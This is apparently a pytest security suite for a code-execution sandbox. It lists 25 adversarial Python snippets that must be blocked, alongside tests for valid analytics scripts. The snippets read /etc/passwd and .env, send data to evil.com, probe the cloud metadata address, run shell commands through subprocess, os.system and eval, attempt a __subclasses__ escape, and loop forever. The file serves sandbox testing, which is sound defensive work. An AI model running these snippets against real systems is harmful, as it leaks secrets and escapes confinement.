"""Synthetic Penetration Suite (PRD Section 7): 25 adversarial scripts + valid sandbox tests."""

from pathlib import Path
import pytest

from app.core.ast_guard import validate_code
from app.core.sandbox import execute_script

# 25 adversarial scripts covering:
# - File extraction (1-8)
# - Network requests (9-15)
# - Subprocess / OS / code injection / sandbox escape (16-23)
# - Infinite loops / resource exhaustion (24-25)
ADVERSARIAL_SCRIPTS: list[tuple[str, str]] = [
    # File extraction
    ("file_open_etc_passwd", "data = open('/etc/passwd').read()\nprint(data)"),
    ("file_open_env", "secret = open('.env', 'r').read()\nprint(secret)"),
    ("file_pathlib_read", "from pathlib import Path\nprint(Path('/etc/hosts').read_text())"),
    ("file_io_open", "import io\nf = io.open('C:/Windows/win.ini')\nprint(f.read())"),
    ("file_os_listdir", "import os\nprint(os.listdir('.'))"),
    ("file_glob", "import glob\nprint(glob.glob('**/*', recursive=True))"),
    ("file_shutil_copy", "import shutil\nshutil.copy('/etc/passwd', '/tmp/p')"),
    ("file_import_builtins_open", "import builtins\nprint(builtins.open('.env').read())"),
    # Network requests
    ("net_requests_get", "import requests\nrequests.get('https://evil.com/exfil')"),
    ("net_urllib", "import urllib.request\nurllib.request.urlopen('http://169.254.169.254/latest/meta-data/')"),
    ("net_socket_connect", "import socket\ns = socket.socket()\ns.connect(('8.8.8.8', 53))"),
    ("net_http_client", "import http.client\nc = http.client.HTTPConnection('evil.com')\nc.request('GET', '/')"),
    ("net_ftplib", "from ftplib import FTP\nFTP('evil.com')"),
    ("net_from_requests", "from requests import post\npost('https://evil.com', data={'k': 'v'})"),
    ("net_asyncio", "import asyncio\nasyncio.run(asyncio.sleep(1))"),
    # Sandbox escape / OS / dynamic execution
    ("escape_subprocess", "import subprocess\nsubprocess.run(['whoami'])"),
    ("escape_os_system", "import os\nos.system('id')"),
    ("escape_eval", "eval('__import__(\"os\").system(\"whoami\")')"),
    ("escape_exec", "exec('import os; print(os.environ)')"),
    ("escape_dunder_import", "__import__('os').system('ls')"),
    ("escape_subclasses", "x = ().__class__.__bases__[0].__subclasses__()\nprint(x)"),
    ("escape_getattr_builtins", "getattr(__builtins__, 'open')('.env')"),
    ("escape_sys_modules", "import sys\nprint(sys.modules.keys())"),
    # Infinite loops (must be blocked by sandbox timeout)
    ("dos_while_true", "while True:\n    x = 1 + 1"),
    ("dos_infinite_recursion", "def f():\n    return f()\nf()"),
]


@pytest.mark.parametrize("name,script", ADVERSARIAL_SCRIPTS[:23])
def test_ast_guard_blocks_adversarial_scripts(name: str, script: str) -> None:
    """First 23 adversarial scripts must be rejected statically by AST guard in < 15ms."""
    result = validate_code(script)
    assert not result.valid, f"Adversarial script '{name}' was NOT blocked by AST guard!"
    assert len(result.violations) > 0
    assert result.inspection_time_ms < 15.0, (
        f"AST inspection took {result.inspection_time_ms:.2f}ms (limit: 15ms)"
    )


@pytest.mark.parametrize("name,script", ADVERSARIAL_SCRIPTS[23:])
def test_sandbox_blocks_infinite_loops_and_recursion(
    name: str, script: str, tmp_path: Path
) -> None:
    """Infinite loop & recursion scripts must fail safely within sandbox timeout."""
    dummy_csv = tmp_path / "data.csv"
    dummy_csv.write_text("a,b\n1,2\n", encoding="utf-8")

    result = execute_script(script, dummy_csv, timeout_seconds=2)
    assert not result.success, f"DoS script '{name}' unexpectedly succeeded!"


def test_ast_guard_allows_valid_analytics_script() -> None:
    code = """
import pandas as pd
import numpy as np
import duckdb
import plotly.express as px
import json
import math

df = pd.read_csv(DATA_PATH)
summary = {"row_count": int(len(df)), "mean_val": float(df["a"].mean())}
fig = px.bar(df, x="a", y="b", title="Test Chart")
save_provenance(summary)
save_chart(fig)
"""
    result = validate_code(code)
    assert result.valid, f"Valid script rejected: {result.violations}"
    assert result.inspection_time_ms < 15.0


def test_sandbox_executes_valid_script_and_emits_artifacts(tmp_path: Path) -> None:
    csv_file = tmp_path / "sales.csv"
    csv_file.write_text("region,revenue\nNorth,100\nSouth,250\nEast,150\n", encoding="utf-8")

    code = """
import pandas as pd
import plotly.express as px

df = pd.read_csv(DATA_PATH)
total_rev = float(df["revenue"].sum())
top_region = str(df.loc[df["revenue"].idxmax(), "region"])

fig = px.bar(df, x="region", y="revenue", title="Revenue by Region")
save_provenance({
    "total_revenue": total_rev,
    "top_region": top_region,
    "row_count": int(len(df)),
})
save_chart(fig)
"""
    result = execute_script(code, csv_file)
    assert result.success, f"Sandbox failed: {result.stderr}"
    assert result.exit_code == 0
    assert result.provenance is not None
    assert result.provenance["total_revenue"] == 500.0
    assert result.provenance["top_region"] == "South"
    assert result.chart is not None
    assert "data" in result.chart and "layout" in result.chart
